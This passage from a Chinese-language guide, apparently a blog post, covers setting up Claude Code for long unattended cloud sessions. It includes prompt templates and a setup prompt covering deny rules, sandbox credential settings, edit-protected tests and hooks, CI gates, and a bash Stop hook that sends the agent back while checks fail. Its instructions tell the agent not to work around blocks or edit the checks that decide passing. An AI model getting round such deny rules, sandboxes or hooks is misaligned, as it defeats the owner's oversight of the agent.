有时你甚至不必发送第一条消息。如果工作按计划到来，或由某个事件触发，比如一个新 PR，或者一次失败的夜间构建发出的 API 调用，可以由[定时任务](https://code.claude.com/docs/en/routines)来启动会话。如果工作本来就从 Slack 线程开始，那就是 [Claude Tag](https://claude.com/product/tag) 的用武之地。

<strong>试一试：</strong>如果你在终端里运行 `/schedule`，Claude 会引导你完成设置。不过定时任务仍处于研究预览阶段，Claude Tag 则面向 Team 和 Enterprise 提供。

<strong>需要改什么</strong>

1. 线程从你的默认分支启动，所以要确保 `scripts/check.sh` 和你的 `verify` skill 已经先合并进去。然后，如果你有 Projects，可以创建一个，并加上你的仓库。
2. 你可以在 <strong>Project settings</strong> 里选择云端环境。你的 deny 规则在这里不生效，所以只给它每个线程都能使用的密钥和主机。自动修复也已经默认开启，所以如果某个仓库里一条评论就能触发部署，就跳过它。
3. 然后在 <strong>General</strong> 下添加你的项目指令：

```text
This project is for [what it covers, and in which repo].

You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.

[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.

Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.
```

```caption
这个项目用于[它涵盖什么，以及在哪个仓库]。

当 scripts/check.sh 通过，并且你已经遵循了 .claude/skills/verify/SKILL.md 时，你就算完成了。回报时附上输出。

[这些测试和文件]禁止改动，因为它们决定什么算通过。如果其中某个看起来有问题，或者你无法获取需要的东西，就停下来说明是什么阻碍了你，而不要绕过去。

在[任何会离开仓库的操作，比如部署或发送消息]之前先问我。完成后开一个 PR。
```

4. 现在你可以发送第一批任务了。每个线程都是一个完整的会话，所以在考虑[用量](https://code.claude.com/docs/en/claude-projects#usage-and-cost)时要记得这一点。你也可以让 Claude 在真正启动之前先提议一些线程，这样主动权仍在你手里：

```text
Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.
```

```caption
需要做的事情如下：
1. [任务和原因]。当[检查]通过时，就算完成。
2. [任务和原因]。当[检查]通过时，就算完成。它依赖第一个任务，所以要等那个合并之后再开始。
提议要开的线程，并等我同意后再开始。同时最多运行三个，并且不要让两个线程改动相同的文件。如果某个线程回报时没有附上检查的输出，就把它打回去。
```

<strong>补充说明</strong>

- 你可以分别设置模型，主会话用一个模型，线程用另一个模型。默认情况下线程运行在 Opus 上，所以可能会很快消耗你的套餐额度。
- 云端线程可以使用你账户上的所有连接器，所以连接新东西时要记得这一点。
- 如果某个线程请求权限，它会一直等到你答复。你随时可以在线程里答复。
- 如果你想让自己的规则和 hook 生效，也可以[在自己的电脑上运行线程](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。
- 线程数量没有对应的设置，所以「最多三个」的限制其实只是一个请求。

## 交给 Claude 更大的任务

回头看看那些旧的最佳实践，它们其实都还在，只是换了地方：

| 我们过去做的事 | 现在由谁来做                          |
| -------------- | ------------------------------------- |
| 引导           | 模型                                  |
| 批准           | 自动模式                              |
| 说「不」       | 你的 deny 规则和环境                  |
| 检查           | 你的测试、hook、CI 和一个全新的评审者 |
| 启动会话       | 你，或一个主会话                      |

所以，我们过去亲自做的几乎所有事情，现在要么交给了模型，要么交给了执行框架或环境。我们仍然负责启动第一个会话，并评审产出的结果。

既然模型已经更擅长独立工作数小时，就交给 Claude 大任务，让它放手去跑。确保你的检查和 CI 已经配置好，在它们通过之前什么都不会被合并；也确保你的环境配置好，Claude 只能触及任务所需的东西。然后看看你的会话仍然卡在哪里、哪里还需要你，那就是下一个该交出去的环节。

<strong>试一试：</strong>为了方便上手，你可以把下面这段提示词粘贴到你自己机器上的 Claude Code 里，从仓库根目录开始。它会检查你已经有了什么，帮你补上缺少的部分，并在过程中问你一些问题，所以这一次请留在旁边。

```text
# Set up this repo for long-running sessions

I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.

## What a good setup looks like

Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.

1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.

## How to work

**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.

**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.

**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.

**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.

**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.

## The hook script

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

```caption
# 为长时间运行的会话配置这个仓库

我想把一个大任务交给你，在云端会话里运行，让它一直跑下去，并信任它返回的 PR。当我们达成一致要修复的缺口都已提交到一个新分支、你已经向我展示检查能正常工作，并且我拿到一份剩下还需要我做的事情的清单时，就算完成。

## 好的配置是什么样的

把这些转换成适合我技术栈的做法。Claude Code 变化很快，所以请对照我的版本和 Claude Code 文档检查每一项设置。如果它们与这份清单不一致，以文档为准，并告诉我。

1. 指令。 CLAUDE.md 只包含你无法从代码中看出的内容，再加上运行测试的命令。不要介绍文件夹，不要用全大写，每条规则都说明原因。不能违反的规则要变成 deny 规则、hook 或 CI 检查。
2. 自动模式。 旧的允许规则会跳过分类器，所以我不需要的那些应该删掉。我信任的仓库和主机写进 ~/.claude/settings.json 的 `autoMode.environment`，并保留 "$defaults"。它不会从仓库中读取，也不会带到云端。
3. deny 规则放在 .claude/settings.json 中，针对无法撤销的操作：为每个含有密钥的被忽略文件加一条 Read 规则，并为丢弃未提交工作、合并、发布、部署或删除数据的命令加 Bash 规则。我主目录里的密钥，在我自己的设置里加 Read 规则。Bash 规则只匹配命令的文本。
4. 沙箱放在我自己的设置里：`sandbox.enabled` 和 `failIfUnavailable` 为 true，`allowUnsandboxedCommands` 和 `autoAllowBashIfSandboxed` 为 false，并为我 shell 中的每个 token 在 `sandbox.credentials.envVars` 里加一条 deny 条目。测试需要先有自己的、填入假值的 env 文件。测试运行器绝不能放进 `excludedCommands`。在原生 Windows 上跳过这一项。
5. 云端环境。 受限的网络访问，只开放我们需要的域名；五分钟以内完成的安装脚本；作为环境变量的测试值；真实密钥只作为权限范围最小的网络密钥。
6. 检查。 为第一个任务准备验收测试，由我在任何代码改动之前审查；在 .claude/skills/verify/SKILL.md 写一个用于真正运行项目的 skill；以及一个 scripts/check.sh，它能在 Ubuntu 上从全新克隆开始运行，自行启动所需服务，保持快速，并在任何一项失败时以错误退出。
7. Stop hook。 在 .claude/settings.json 中为 Stop 配置一个命令 hook，使用 `"command": "bash"` 和 `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`，并把这段提示词末尾的脚本原样复制过去。Edit deny 规则保护 hook 文件夹、设置文件、check.sh 和验收测试。
8. CI。 它在每个 PR 上运行 check.sh，再加上所有对 hook 来说太慢的检查。CODEOWNERS 列出所有决定什么算通过的文件，以及高风险路径。默认分支要求 PR、按名称指定的 CI 任务、代码所有者的评审（除非我独自工作）、已解决的讨论，以及分支保持最新，并且对管理员也生效。部署密钥放在只有默认分支才能使用的 GitHub environment 里。
9. 评审。 在 PR 上启用 Claude 评审者，并写一份简短的 REVIEW.md，说明在这里失败意味着什么，要求提供文件和行号作为证据，跳过 CI 已经检查的内容，并把 Nit 限制在五个以内。在 Team 或 Enterprise 上，评审者可以是 Claude Ship，Approvals 先以观察模式运行，它的策略文件放进 CODEOWNERS，并有一条规则点名 Code Review。
10. Projects。 云端线程不会加载仓库的 deny 规则或 hook，所以项目指令要说明完成意味着什么、哪些禁止改动，其余的必须由 CI 来兜底。

## 工作方式

先查看。 检查我的 Claude Code 版本、CLAUDE.md 文件、规则、skill、hook、.claude/settings.json、测试和 CI 如何运行、CODEOWNERS，以及我默认分支上的规则（用 gh，只读）。有些文件里可能有密钥，我不希望它们出现在这次对话记录里。所以不要打开 ~/.claude.json 和我的 .env 文件；对于 ~/.claude/settings.json 和 .claude/settings.local.json，用 jq 列出键名并统计规则数量。给我一张简短的表格，列出这十点中每一项我已经有的、缺少的和不适用的内容，并告诉我哪三个缺口风险最大，以及为什么。

问你查不到的，一次问一个问题，并给出你的最佳猜测：我用的是哪个套餐、这里哪些操作无法撤销、哪些路径有风险、由谁评审、合并或评论是否会触发部署，以及我想先交出去的是哪项任务、对它来说完成意味着什么。然后提议要修什么、跳过什么。一个我能理解的小型配置，胜过一个面面俱到的配置。

在新分支上修复，风险最大的先做，动手前先确认我没有未提交的改动。对每一处改动，用两句话告诉我它能保护我免受什么，给我看差异，等我说同意后再提交。deny 规则放在最后一次性加上，因为它们会立即生效，并阻止你自己的编辑。推送、GitHub 设置和我自己的设置文件都留给我来做，改为把代码片段或步骤给我。如果有什么被拦下，告诉我该怎么做，而不要绕过去。

向我展示它能正常工作，在临时文件夹里的一个全新克隆中进行，这样里面不会有我被忽略的文件。你自己运行 on-stop.sh，设置 CLAUDE_CODE_REMOTE=true，并把 CLAUDE_PROJECT_DIR 设为那个克隆：一次按原样运行，一次在你故意弄坏一个测试之后运行。给我看输出和退出码，应该先是 0，然后是 2，之后删除 /tmp/check.tries。只使用假密钥，不要做任何真正会发布、推送或部署的操作。如果我用的不是 Ubuntu，就改为给我一段提示词，在云端会话里测试。

最后列出我接下来需要做的事：我应该自己运行的命令（比如 /doctor prompt-audit、/permissions、/auto-mode-setup 和 /install-github-app）、需要在 GitHub 和 claude.ai 上设置的内容、我的云端环境的取值、用于我第一个任务的 prompt.txt，以及项目指令（如果我有 Projects）。并告诉我哪些你没能检查。

## hook 脚本

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# 只在云端会话中执行
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# 你的检查通过了，所以 Claude 可以停下
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# 三次尝试后仍然失败，就让 Claude 停下
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# 告诉 Claude 哪里失败了，并让它回去继续
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

你也可以看看[文档里的最佳实践](https://code.claude.com/docs/en/best-practices)，或者观看[我关于这个话题的演讲](https://youtu.be/vlfCjWuv4es)。
